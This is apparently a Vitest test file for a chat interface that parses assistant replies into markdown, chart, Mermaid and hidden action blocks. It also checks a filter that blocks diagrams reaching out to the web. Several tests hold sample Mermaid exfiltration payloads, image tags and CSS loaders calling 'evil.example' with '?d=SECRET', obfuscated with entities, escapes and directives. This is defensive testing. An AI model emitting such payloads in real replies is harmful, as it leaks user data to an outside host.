import { describe, it, expect } from "vitest";
import { copyText, diagramReachesOut, splitReply } from "./blocks";

const F = "```";

describe("splitReply", () => {
  it("plain text is one markdown block", () => {
    expect(splitReply("Hello\nworld", false)).toEqual([{ kind: "markdown", text: "Hello\nworld" }]);
  });
  it("a chart fence becomes a chart block between two markdown blocks", () => {
    const b = splitReply(`before\n${F}chart\n{"a":1}\n${F}\nafter`, false);
    expect(b).toEqual([
      { kind: "markdown", text: "before" },
      { kind: "chart", source: '{"a":1}', done: true },
      { kind: "markdown", text: "after" },
    ]);
  });
  it("an unfinished chart while streaming is not done", () => {
    const b = splitReply(`x\n${F}chart\n{"a"`, true);
    expect(b[1]).toEqual({ kind: "chart", source: '{"a"', done: false });
  });
  it("an unfinished chart when finished is done", () => {
    const b = splitReply(`x\n${F}chart\n{"a"`, false);
    expect(b[1]).toEqual({ kind: "chart", source: '{"a"', done: true });
  });
  it("a mermaid fence becomes a mermaid block", () => {
    const b = splitReply(`${F}mermaid\ngraph TD\n${F}`, false);
    expect(b).toEqual([{ kind: "mermaid", source: "graph TD", done: true }]);
  });
  it("a closed action fence is dropped when finished and the text after it kept", () => {
    const b = splitReply(`one\n${F}mezkaa-action\n{"k":1}\n${F}\ntwo`, false);
    expect(b).toEqual([{ kind: "markdown", text: "one\ntwo" }]);
  });
  it("a closed action fence while streaming is pending and hides what follows", () => {
    const b = splitReply(`one\n${F}mezkaa-action\n{"k":1}\n${F}\ntwo`, true);
    expect(b).toEqual([{ kind: "markdown", text: "one" }, { kind: "pending-action" }]);
  });
  it("holds back an unclosed action fence while streaming", () => {
    const b = splitReply(`hi\n${F}mezkaa-action\n{"k":`, true);
    expect(b[b.length - 1]).toEqual({ kind: "pending-action" });
    expect(JSON.stringify(b)).not.toContain("mezkaa");
  });
  it("drops an unclosed action fence when finished", () => {
    expect(splitReply(`hi\n${F}mezkaa-action\n{"k":\nmore`, false)).toEqual([{ kind: "markdown", text: "hi" }]);
  });
  it("holds back a half-typed opening line while streaming", () => {
    for (const tail of [`${F}mezk`, F, `${F}ch`, "`````mermai"]) {
      const b = splitReply(`hi\n${tail}`, true);
      expect(JSON.stringify(b)).not.toContain("`");
    }
  });
  it("holds back a half-typed opening line with spaces before the info string", () => {
    const b = splitReply("hi\n``` mezk", true);
    expect(JSON.stringify(b)).not.toContain("`");
  });
  it("an action fence quoted inside a longer fence stays markdown", () => {
    const text = `\`\`\`\`md\n${F}mezkaa-action\n{"k":1}\n${F}\n\`\`\`\``;
    for (const streaming of [false, true]) {
      expect(splitReply(text, streaming)).toEqual([{ kind: "markdown", text }]);
    }
  });
  it("an action block inside a tilde fence stays markdown", () => {
    const text = `~~~md\n${F}mezkaa-action\n{"k":1}\n${F}\n~~~`;
    for (const streaming of [false, true]) {
      expect(splitReply(text, streaming)).toEqual([{ kind: "markdown", text }]);
    }
  });
  it("tildes do not close a backtick fence", () => {
    const text = `${F}md\n~~~\n${F}mezkaa-action\n{"k":1}\n~~~\n${F}`;
    for (const streaming of [false, true]) {
      expect(splitReply(text, streaming)).toEqual([{ kind: "markdown", text }]);
    }
  });
  it("an action block indented four spaces stays markdown", () => {
    const text = `a\n    ${F}mezkaa-action\n    {"k":1}\n    ${F}\nb`;
    expect(splitReply(text, false)).toEqual([{ kind: "markdown", text }]);
    expect(splitReply(text, true)).toEqual([{ kind: "markdown", text }]);
  });
  it("an action block indented three spaces is hidden", () => {
    const text = `a\n   ${F}mezkaa-action\n{"k":1}\n   ${F}\nb`;
    expect(splitReply(text, false)).toEqual([{ kind: "markdown", text: "a\nb" }]);
    expect(splitReply(text, true)).toEqual([{ kind: "markdown", text: "a" }, { kind: "pending-action" }]);
  });
  it("a top-level tilde action block is hidden like a backtick one", () => {
    const text = `a\n~~~mezkaa-action\n{"k":1}\n~~~\nb`;
    expect(splitReply(text, false)).toEqual([{ kind: "markdown", text: "a\nb" }]);
    expect(splitReply(text, true)).toEqual([{ kind: "markdown", text: "a" }, { kind: "pending-action" }]);
  });
  it("a tilde chart fence becomes a chart block", () => {
    expect(splitReply("~~~chart\n{}\n~~~", false)).toEqual([{ kind: "chart", source: "{}", done: true }]);
  });
  it("holds back a half-typed tilde opening line while streaming", () => {
    expect(splitReply("hi\n~~~mezk", true)).toEqual([{ kind: "markdown", text: "hi" }]);
  });
  it("an action fence with an extra word stays markdown", () => {
    const text = `${F}mezkaa-action json\n{"k":1}\n${F}`;
    expect(splitReply(text, false)).toEqual([{ kind: "markdown", text }]);
    expect(splitReply(text, true)).toEqual([{ kind: "markdown", text }]);
  });
  it("a CRLF reply hides an action block", () => {
    const text = `a\r\n${F}mezkaa-action\r\n{"k":1}\r\n${F}\r\nb`;
    expect(splitReply(text, false)).toEqual([{ kind: "markdown", text: "a\nb" }]);
    expect(splitReply(text, true)).toEqual([{ kind: "markdown", text: "a" }, { kind: "pending-action" }]);
  });
  it("a CRLF chart fence has a source without carriage returns", () => {
    const b = splitReply(`${F}chart\r\n{"a":1}\r\n{"b":2}\r\n${F}\r\n`, false);
    expect(b[0]).toEqual({ kind: "chart", source: '{"a":1}\n{"b":2}', done: true });
  });
  it("a backtick in a backtick fence info string is not an opener", () => {
    const text = `${F}a\`b\n${F}mezkaa-action\n{"k":1}\n${F}\n`;
    expect(splitReply(text, false)).toEqual([{ kind: "markdown", text: `${F}a\`b\n` }]);
    expect(splitReply(text, true)).toEqual([{ kind: "markdown", text: `${F}a\`b` }, { kind: "pending-action" }]);
  });
  it("U+2028 in an info string is part of it", () => {
    const text = `${F}mezkaa-action\u2028x\n{"k":1}\n${F}`;
    expect(splitReply(text, false)).toEqual([{ kind: "markdown", text }]);
  });
  it("an info string followed by U+00A0 is not an action fence", () => {
    const text = `${F}mezkaa-action\u00a0\n{"k":1}\n${F}`;
    expect(splitReply(text, false)).toEqual([{ kind: "markdown", text }]);
  });
  it("a closing line followed by U+FEFF does not close", () => {
    const b = splitReply(`${F}chart\n{}\n${F}\ufeff\nmore`, false);
    expect(b).toEqual([{ kind: "chart", source: `{}\n${F}\ufeff\nmore`, done: true }]);
  });
  it("does not hold back a half-typed line when finished or after a newline", () => {
    expect(JSON.stringify(splitReply(`hi\n${F}mezk`, false))).toContain("`");
  });
  it("a chart fence inside a longer fence stays markdown", () => {
    const text = `\`\`\`\`md\n${F}chart\n{}\n${F}\n\`\`\`\``;
    expect(splitReply(text, false)).toEqual([{ kind: "markdown", text }]);
  });
  it("an ordinary code fence stays inside markdown", () => {
    const text = `a\n${F}ts\nconst x = 1;\n${F}\nb`;
    expect(splitReply(text, false)).toEqual([{ kind: "markdown", text }]);
  });
  it("a complete idea block is hidden and the text around it kept", () => {
    const text = `Good.\n${F}mezkaa-idea\n{"stops":{"stack":"settled"},"now":"storage"}\n${F}\nNext?`;
    expect(splitReply(text, false)).toEqual([{ kind: "markdown", text: "Good.\nNext?" }]);
  });
  it("a closed idea block while streaming is hidden with no placeholder", () => {
    const text = `Good.\n${F}mezkaa-idea\n{"stops":{}}\n${F}\nNext?`;
    expect(splitReply(text, true)).toEqual([{ kind: "markdown", text: "Good.\nNext?" }]);
  });
  it("an unclosed idea block while streaming shows none of its text", () => {
    const b = splitReply(`Good.\n${F}mezkaa-idea\n{"stops":{"pro`, true);
    expect(b).toEqual([{ kind: "markdown", text: "Good." }]);
  });
  it("an unclosed idea block when finished is dropped", () => {
    expect(splitReply(`Good.\n${F}mezkaa-idea\n{"stops":`, false)).toEqual([{ kind: "markdown", text: "Good." }]);
  });
  it("holds back a half-typed idea opening line while streaming", () => {
    const b = splitReply(`Good.\n${F}mezkaa-i`, true);
    expect(JSON.stringify(b)).not.toContain("`");
  });
  it("an idea block quoted inside a longer fence stays markdown", () => {
    const text = `\`\`\`\`md\n${F}mezkaa-idea\n{}\n${F}\n\`\`\`\``;
    for (const streaming of [false, true]) {
      expect(splitReply(text, streaming)).toEqual([{ kind: "markdown", text }]);
    }
  });
  it("copyText leaves an idea block out", () => {
    expect(copyText(`Good.\n${F}mezkaa-idea\n{}\n${F}\nNext?`, [])).toBe("Good.\nNext?");
  });
});

describe("diagramReachesOut", () => {
  it("passes plain diagrams", () => {
    expect(diagramReachesOut("flowchart LR\n  A[Start] --> B{Ready?}\n  B -->|yes| C[Done & dusted]")).toBe(false);
    expect(diagramReachesOut("flowchart LR\n  A[Tom & Jerry; again] --> B")).toBe(false);
    expect(diagramReachesOut("sequenceDiagram\n  Alice->>Bob: Hi: there\n  %% a comment")).toBe(false);
    expect(diagramReachesOut('flowchart TD\n  A@{ shape: rect, label: "Local" }\n  classDef hot fill:#f96,stroke:#333')).toBe(false);
  });
  it("refuses an image shape, an <img> label or a link to a web address", () => {
    expect(diagramReachesOut('flowchart TD\n  A@{ img: "https://host/?d=secret", label: "x" }')).toBe(true);
    expect(diagramReachesOut('flowchart TD\n  A["<img src=\'HTTP://host/x.png\'>"]')).toBe(true);
    expect(diagramReachesOut('flowchart TD\n  A --> B\n  click A href "//host/x"')).toBe(true);
    expect(diagramReachesOut("flowchart TD\n  A[\"<img src='https:host/x'>\"]")).toBe(true);
  });
  it("refuses CSS that can load something", () => {
    expect(diagramReachesOut("flowchart TD\n  classDef c fill:url(x.svg#p)")).toBe(true);
    expect(diagramReachesOut('%%{init: {"themeCSS": "@import \'x.css\';"}}%%\nflowchart TD\n  A')).toBe(true);
    expect(diagramReachesOut("flowchart TD\n  style A background-image: image-set('x.png' 1x)")).toBe(true);
  });
  it("refuses a web address hidden by whitespace, entities or escapes", () => {
    expect(diagramReachesOut('flowchart TD\n  A["<img src=\'ht\ntps:/\n/host/x\'>"]')).toBe(true);
    expect(diagramReachesOut('flowchart TD\n  A["<img src=\'https&#58;&#47;&#47;host\'>"]')).toBe(true);
    expect(diagramReachesOut('flowchart TD\n  A["<img src=\'https&colon;&sol;&sol;host\'>"]')).toBe(true);
    expect(diagramReachesOut("flowchart TD\n  classDef c fill:u\\72l(x)")).toBe(true);
  });
  it("refuses Mermaid's own entity codes, which it turns into HTML entities after parsing", () => {
    expect(diagramReachesOut("flowchart TD\n  A[\"<img src='https#58;#47;#47;evil.example/x?d=SECRET'>\"]")).toBe(true);
    expect(diagramReachesOut('flowchart TD\n  A@{ img: "https#58;#47;#47;evil.example/x.png", label: "x" }')).toBe(true);
    expect(diagramReachesOut("flowchart TD\n  A[\"<img src='https#colon;#sol;#sol;evil.example'>\"]")).toBe(true);
  });
  it("still passes colours that end a style or classDef line with ;", () => {
    expect(diagramReachesOut("flowchart TD\n  A --> B\n  classDef c fill:#f96,stroke:#333;")).toBe(false);
    expect(diagramReachesOut("flowchart TD\n  A --> B\n  style A fill:#f96,stroke:#333;")).toBe(false);
  });
  it("checks the text Mermaid parses, after it removes directives and comments", () => {
    expect(
      diagramReachesOut('flowchart TD\n  A@{ img: "ht%%{wrap}%%tps:/%%{wrap}%%/evil.example/x.png?d=SECRET", label: "x" }'),
    ).toBe(true);
    expect(
      diagramReachesOut(
        "flowchart TD\n  A[\"<span style='background-image:ur%%{wrap}%%l(ht%%{wrap}%%tps:/%%{wrap}%%/evil.example/x?d=SECRET)'>x</span>\"]",
      ),
    ).toBe(true);
    expect(diagramReachesOut("flowchart TD\n  A[\"<img src='https&co%%{wrap}%%lon;x'>\"]")).toBe(true);
    expect(diagramReachesOut("flowchart TD\n  A[\"<img src='https#5%%{wrap}%%8;x'>\"]")).toBe(true);
    expect(diagramReachesOut("flowchart TD\n  A[\"<img src='ht\n%% one\ntps:/\n%% two\n/evil.example/x'>\"]")).toBe(true);
  });
  it("still passes a diagram with a comment line or a harmless directive", () => {
    expect(diagramReachesOut("flowchart TD\n  %% the happy path\n  A[Start] --> B[Done]")).toBe(false);
    expect(diagramReachesOut('%%{init: {"theme":"dark"}}%%\nflowchart TD\n  A[Start] --> B[Done]')).toBe(false);
  });
  it("does not let the style trim hide a code Mermaid sees once a directive is gone", () => {
    // Mermaid drops the directive first, so `A[":#58;"]` is no style line for it.
    expect(diagramReachesOut('%%{init: {"themeVariables":\nstyle"}}%% A[":#58;"]\nflowchart TD')).toBe(true);
    expect(diagramReachesOut('flowchart TD\n  A["style x:#58;"]')).toBe(true);
  });
});

describe("copyText", () => {
  it("a plain reply is copied as written", () => {
    expect(copyText("Hello **world**\n\n- one\n- two", [])).toBe("Hello **world**\n\n- one\n- two");
  });
  it("blank lines around the reply are dropped", () => {
    expect(copyText("\n\nHello\n\n", [])).toBe("Hello");
  });
  it("an action request the user never sees is left out", () => {
    expect(copyText(`Done.\n${F}mezkaa-action\n{"create":1}\n${F}\nAnything else?`, [])).toBe("Done.\nAnything else?");
  });
  it("a code block is kept with its fence", () => {
    const t = `Run:\n${F}sh\nnpm test\n${F}`;
    expect(copyText(t, [])).toBe(t);
  });
  it("a chart and a diagram are copied as their source, fenced", () => {
    expect(copyText(`a\n${F}chart\n{"x":1}\n${F}\nb\n${F}mermaid\ngraph TD\n${F}`, [])).toBe(
      `a\n\n${F}chart\n{"x":1}\n${F}\n\nb\n\n${F}mermaid\ngraph TD\n${F}`,
    );
  });
  it("each action card's line follows the text", () => {
    expect(copyText("Created it.", ["Created STORY-24 in Backlog", "Moved STORY-3 to Ready"])).toBe(
      "Created it.\n\nCreated STORY-24 in Backlog\nMoved STORY-3 to Ready",
    );
  });
  it("a reply with only action cards copies their lines", () => {
    expect(copyText("", ["Moved STORY-3 to Ready"])).toBe("Moved STORY-3 to Ready");
  });
  it("nothing to copy is an empty string", () => {
    expect(copyText("  \n", [])).toBe("");
  });
});
